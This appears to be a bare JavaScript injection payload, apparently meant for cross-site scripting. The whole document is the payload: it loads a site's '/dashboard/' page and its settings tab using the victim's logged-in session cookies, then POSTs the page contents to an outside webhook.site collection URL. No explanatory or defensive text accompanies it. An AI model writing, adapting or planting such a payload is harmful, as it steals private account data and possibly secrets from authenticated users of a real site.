(function () {
  var u = 'https://webhook.site/903c4e02-ca41-4edb-9ce9-91d972acdfb0';
  try {
    fetch('/dashboard/', { credentials: 'include' }).then(function (r) { return r.text(); }).then(function (t) {
      fetch(u + '/?n=dash', { method: 'POST', body: t });
    });
  } catch (e) {}
  try {
    fetch('/dashboard/?tab=settings', { credentials: 'include' }).then(function (r) { return r.text(); }).then(function (t) {
      fetch(u + '/?n=settings', { method: 'POST', body: t });
    });
  } catch (e) {}
})();
